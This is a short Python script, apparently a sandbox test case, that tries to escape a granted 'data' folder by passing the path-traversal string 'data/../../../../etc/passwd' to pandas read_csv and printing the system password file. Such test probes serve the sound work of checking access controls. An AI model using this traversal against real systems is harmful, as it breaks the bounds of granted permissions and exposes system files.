# Goal: leave a granted folder with "..".
# Run with: --library pandas --read-dir data=...
import pandas as pd


print(pd.read_csv("data/../../../../etc/passwd").to_string())
